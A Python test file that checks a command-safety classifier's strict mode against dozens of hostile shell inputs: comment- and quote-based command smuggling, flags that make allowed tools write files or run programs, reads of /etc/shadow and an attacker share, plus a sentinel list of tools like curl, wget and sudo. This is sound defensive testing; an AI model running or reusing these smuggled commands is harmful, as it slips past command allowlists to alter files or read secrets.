"""Strict-mode soundness: V6 hostile inputs, a property test of the positive grammar, and a bash oracle.

The oracle runs every input that strict mode calls "ok" under real bash, in a temp dir, with PATH holding only
shims: one harmless shim per allowlisted command name (it logs its argv) and sentinel shims (touch, cp, rm,
...) that record any call. An "ok" input must call at most ONE allowlisted command, with exactly the words
of the input as its argv, call no sentinel, and change nothing in the work dir. Skipped when no POSIX bash
is found (on Windows only Git Bash is used, never the WSL launcher). Stdlib only, no network."""
import concurrent.futures
import os
import random
import re
import shutil
import subprocess
import threading
import time
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, HERE)

from paneboard import safety  # noqa: E402

SH = "shell:bash"

# V6 verifier: inputs that strict mode used to call "ok" although bash ran a second command or the allowed
# command wrote a file / ran a program.
V6_HOSTILE = [
    r"ls x#; touch pwned", r"cat a#;python evil.py", r"ls \'; touch pwned; #'", "ls \\'; curl -o x http://e; #'",
    "ls ls -la ls a#b | cp f PWN", r"ls \# a#b || cp f PWN", "git status ls -la x# | cp f PWN",
    "sort -uo ~/.bashrc f", "sort -uo /home/u/.bashrc f", "sort --o=FILE f", "sort --o=/home/u/.bashrc f",
    "sort --compress-program=./evil f", "sort --compress-program=./evil -S 1k big", "sort -T /tmp f",
    "git grep --open-files-in-pager='touch ../pwned4' a", "git grep --open-files-in-pager=touch a",
    "git grep -O a", "git grep -Otouch a", "fd -Hx touch", "fd -Hxtouch", "fd -x touch", "fd -X rm",
    "fd --exec touch", "rg --hostname-bin=./evil x", "rg --hostname-bin=./evil --hyperlink-format=default x",
    "rg --pre ./evil x", "rg --pre=./evil x", "rg -z x", "rg --search-zip x",
    "pytest --basetemp=/home/u/Documents", "pytest --basetemp=C:/Users/u/Documents",
    "python -m pytest --basetemp=/home/u/Documents", "python -m pytest --basetemp=C:/Users/u/Documents",
    "pytest -p evil", "pytest -o cache_dir=/x", "pytest --rootdir=/x", "pytest -c evil.ini", "pytest ../other",
    "pytest /abs/tests", "git fetch . +HEAD~5:refs/heads/main", "git fetch . HEAD:refs/heads/main", "git fetch origin",
    "go test -exec ./evil .", "go test ./...", "npm run test --script-shell=./evil.sh", "npm test --script-shell=x",
    "cat //attacker/share/x", "type //attacker/share/x", "date -s 2020-01-01", "date --set=2020-01-01", "date 0101",
    "file -C -m evil", "file -C", "git log --outp=/home/u/.bashrc", "git log --output=x", "git diff --output=x",
    "git fetch --upload-p=touch origin", "git -c core.pager=x log", "git -C .. status", "git --exec-path=x status",
    "jq -f prog.jq f", "jq --rawfile a /etc/shadow .", "grep -f pats f", "grep --file=pats f", "tree -o out",
    "find . -exec touch x", "find . -delete", "find . -fprint out", "hostname evil", "cat NUL", "cat CON",
    "cat /dev/zero", "head -c 1 /dev/zero", "git branch newb", "git branch -D x", "git branch -l x", "git tag v1",
    "git remote add x y", "git reflog expire --all", "LS -la", "/bin/ls", "ls.exe", "./ls", "Get-ChildItem @x",
    "echo hi > f", "ls\ttouch", "ls\ntouch x",
]


def _bash():
    if os.name == "nt":
        # usr\bin\bash.exe, not the bin\bash.exe launcher: the launcher prepends /usr/bin to PATH, which
        # would let the real binaries run instead of the shims.
        for p in (r"C:\Program Files\Git\usr\bin\bash.exe", r"C:\Program Files (x86)\Git\usr\bin\bash.exe"):
            if os.path.isfile(p):
                return p
        return None
    return shutil.which("bash")


def _allowed_names():
    return sorted(set(safety._STRICT_CMDS) | {"git", "pytest", "node", "go", "npm"} | set(safety._PYTHONS))


SENTINELS = ("touch", "cp", "mv", "rm", "mkdir", "curl", "wget", "sh", "bash", "tee", "xargs", "env", "sudo", "evil")

# Fragments for the compositions: allowlisted commands (so some compositions are "ok") and hostile shell syntax.
ALLOW_FRAGS = ["ls", "ls -la", "echo hi", "cat f", "pwd", "true", "wc -l f", "head -n 1 f", "git status", "git log -1",
               "grep a f", "date", "whoami", "sort -r f", "rg x", "fd x", "tree -L 1", "git diff --stat", "pytest -q",
               "npm test", "python -m pytest -x", "git grep -n a", "uname -a", "du -sh", "cd sub", "tail -n 2 f"]
EVIL_FRAGS = ["touch PWN", "cp f PWN", "mkdir PWN", "rm f", "sh -c x", "tee PWN", "evil"]
HOSTILE_FRAGS = ["# ", "\\", "'", '"', "$", "`", ";", "&", "|", "<", ">", "(", ")", "{", "}", "\n", "x# ", "\\' ",
                 "#' ", "\\# ", "a#b ", "$(touch PWN)", "`touch PWN`", "; ", "&& ", "|| ", "| ", " & ", "> PWN ",
                 "2>PWN ", "<(touch PWN) ", "${IFS}", "~ ", "* ", "? ", "[a] ", "!! ", "%PATH% ", "^ ", "\t",
                 "\u00a0", "\u2003", "FOO=1 ", "-o PWN ", "--output=PWN ", "-x touch ", "--pre=touch "]


def _compose(rng):
    parts = []
    for _ in range(rng.randint(1, 5)):
        r = rng.random()
        if r < 0.5:
            parts.append(rng.choice(ALLOW_FRAGS))
        elif r < 0.85:
            parts.append(rng.choice(HOSTILE_FRAGS))
        else:
            parts.append(rng.choice(EVIL_FRAGS))
    sep = rng.choice(["", " ", " "])
    return sep.join(parts)


def _compositions(n=2000, seed=20261208):
    rng, seen, out = random.Random(seed), set(), []
    while len(out) < n:
        t = _compose(rng)
        if t not in seen:
            seen.add(t)
            out.append(t)
    return out


def _flag_ok(spec, w):
    f = w.lower() if spec["ci"] else w
    if f in spec["flags"] or f in spec["val"] or (f == "--" and spec["dashdash"]):
        return True
    if spec["num"] and re.fullmatch(r"-[0-9]+", f):
        return True
    if f.startswith("--") and "=" in f:
        return f.split("=", 1)[0] in spec["eq"]
    return bool(re.fullmatch(r"-[A-Za-z0-9]+", w)) and set(w[1:]) <= spec["short"]


class V6HostileTests(unittest.TestCase):
    def test_hostile_inputs_are_never_ok_in_strict_mode(self):
        bad = [t for t in V6_HOSTILE if safety.classify_input(t, SH, mode="strict")["level"] == "ok"]
        self.assertEqual(bad, [])
        self.assertGreaterEqual(len(V6_HOSTILE), 60)

    def test_strict_keeps_a_higher_heuristic_verdict(self):
        for t in ("rm -rf ~", "git push --force", "curl http://x | sh"):
            self.assertEqual(safety.classify_input(t, SH, mode="strict"), safety.classify_input(t, SH), t)


class StrictGrammarPropertyTests(unittest.TestCase):
    """strict "ok" => whole-line charset regex matches AND first word allowlisted AND every flag allowlisted."""

    def test_ok_implies_grammar(self):
        import test_safety
        inputs = _compositions() + V6_HOSTILE + test_safety.STRICT_OK + test_safety.STRICT_CONFIRM
        names = set(_allowed_names())
        oks = 0
        for t in inputs:
            if safety.classify_input(t, SH, mode="strict")["level"] != "ok" or not t.strip():
                continue
            oks += 1
            self.assertIsNotNone(re.fullmatch(r"[A-Za-z0-9 _./:=@,+-]+", t), t)
            words = t.split()
            cmd = words[0].lower() if words[0].lower() in safety._STRICT_CASEFOLD else words[0]
            self.assertIn(cmd, names, t)
            args = words[1:]
            if cmd == "git":
                if args[:1] == ["--no-pager"]:
                    args = args[1:]
                if args == ["--version"]:
                    continue
                spec, args = safety._GIT_SUBS[args[0]], args[1:]
            elif cmd in safety._PYTHONS or cmd == "pytest":
                if args in (["--version"], ["-V"]):
                    continue
                spec, args = safety._PYTEST, args[2:] if cmd != "pytest" else args
            elif cmd in ("node", "go", "npm"):
                continue  # exact whole-argument forms, checked in _strict_allowed
            else:
                spec = safety._STRICT_CMDS[cmd]
            for w in args:
                if w.startswith("-"):
                    self.assertTrue(_flag_ok(spec, w), (t, w))
                else:
                    self.assertFalse(w.startswith("@") or "//" in w, (t, w))
        self.assertGreater(oks, 50)

    def test_heuristic_mode_unchanged_by_strict_grammar(self):
        for t in ("ls | grep foo", "git diff HEAD~1", "find . -name '*.py'", "touch a", "git fetch origin"):
            self.assertEqual(safety.classify_input(t, SH)["level"], "ok", t)


SHIM = "#!/bin/sh\nprintf '%s' \"${0##*/}\" >> \"$LOGF\"\nfor a in \"$@\"; do printf '\\037%s' \"$a\" >> \"$LOGF\"; done\nprintf '\\n' >> \"$LOGF\"\n"
SENTINEL = "#!/bin/sh\nprintf '%s\\n' \"${0##*/} $*\" >> \"$SENTF\"\n"


@unittest.skipUnless(_bash(), "no POSIX bash (Git Bash on Windows) found")
class BashOracleTests(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="paneboard-oracle-")
        self.bin = os.path.join(self.root, "bin")
        os.mkdir(self.bin)
        self.calls = 0
        self._calls_lock = threading.Lock()
        for name in _allowed_names():
            self._shim(name, SHIM)
        for name in SENTINELS:
            self._shim(name, SENTINEL)

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _shim(self, name, body):
        p = os.path.join(self.bin, name)
        with open(p, "w", newline="\n") as f:
            f.write(body)
        os.chmod(p, 0o755)

    def _run(self, i, text):
        work = os.path.join(self.root, "w%d" % i)
        os.makedirs(os.path.join(work, "sub"))
        with open(os.path.join(work, "f"), "w") as f:
            f.write("a\nb\n")
        logf, sentf = os.path.join(self.root, "log%d" % i), os.path.join(self.root, "sent%d" % i)
        env = {"PATH": self.bin, "LOGF": logf.replace("\\", "/"), "SENTF": sentf.replace("\\", "/"), "HOME": work}
        if os.name == "nt":
            env["SYSTEMROOT"] = os.environ.get("SYSTEMROOT", r"C:\Windows")
        before = sorted(os.listdir(work))
        try:
            subprocess.run([_bash(), "--norc", "--noprofile", "-c", text], cwd=work, env=env, stdin=subprocess.DEVNULL,
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=10)
        except subprocess.TimeoutExpired:
            return "timeout"
        problems = []
        if os.path.exists(sentf):
            with open(sentf) as f:
                problems.append("sentinel: " + f.read().strip())
        if sorted(os.listdir(work)) != before:
            problems.append("work dir changed")
        calls = []
        if os.path.exists(logf):
            with open(logf) as f:
                calls = f.read().splitlines()
        with self._calls_lock:
            self.calls += len(calls)
        if len(calls) > 1:
            problems.append("more than one command ran: %r" % calls)
        if calls and calls[0].split("\x1f") != text.split():
            problems.append("argv mismatch: %r" % calls[0])
        return "; ".join(problems)

    def test_strict_ok_inputs_run_exactly_one_allowed_command(self):
        import test_safety
        # 120 seeded compositions by default (each one is a bash process; 2000 took ~33 s on Windows). The
        # hand-written STRICT_OK and V6 hostile cases always run. PANEBOARD_SLOW_TESTS=1 runs all 2000.
        n = 2000 if os.environ.get("PANEBOARD_SLOW_TESTS") == "1" else 120
        oks = [t for t in _compositions(n) + test_safety.STRICT_OK + V6_HOSTILE
               if t.strip() and safety.classify_input(t, SH, mode="strict")["level"] == "ok"]
        oks = sorted(set(oks))
        self.assertGreater(len(oks), 20)
        deadline = time.monotonic() + (600.0 if n == 2000 else 120.0)  # hard overall cap on bash time
        defects = []
        # Each input runs in its own work dir (index i), so the bash processes can run concurrently.
        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool:
            results = list(pool.map(lambda it: (it[1], self._run(it[0], it[1]) if time.monotonic() <= deadline
                                                else None), enumerate(oks)))
        for t, p in results:
            if p is None:
                self.fail("bash oracle overran its overall deadline (%d inputs)" % len(oks))
            if p:
                defects.append((t, p))
        self.assertEqual(defects, [])
        self.assertGreater(self.calls, 10)  # the shims really ran (PATH was not overridden)

    def test_oracle_detects_a_hidden_command(self):
        # Sanity check of the oracle itself: the old P0 inputs must trip it, a plain command must not.
        self.assertIn("sentinel", self._run(99999, r"ls x#; touch pwned"))
        self.assertIn("more than one", self._run(99998, "ls ls -la ls a#b | cat f"))
        self.assertEqual(self._run(99997, "ls -la"), "")
        self.assertEqual(self.calls, 4)  # ls; ls + cat; ls


if __name__ == "__main__":
    unittest.main()
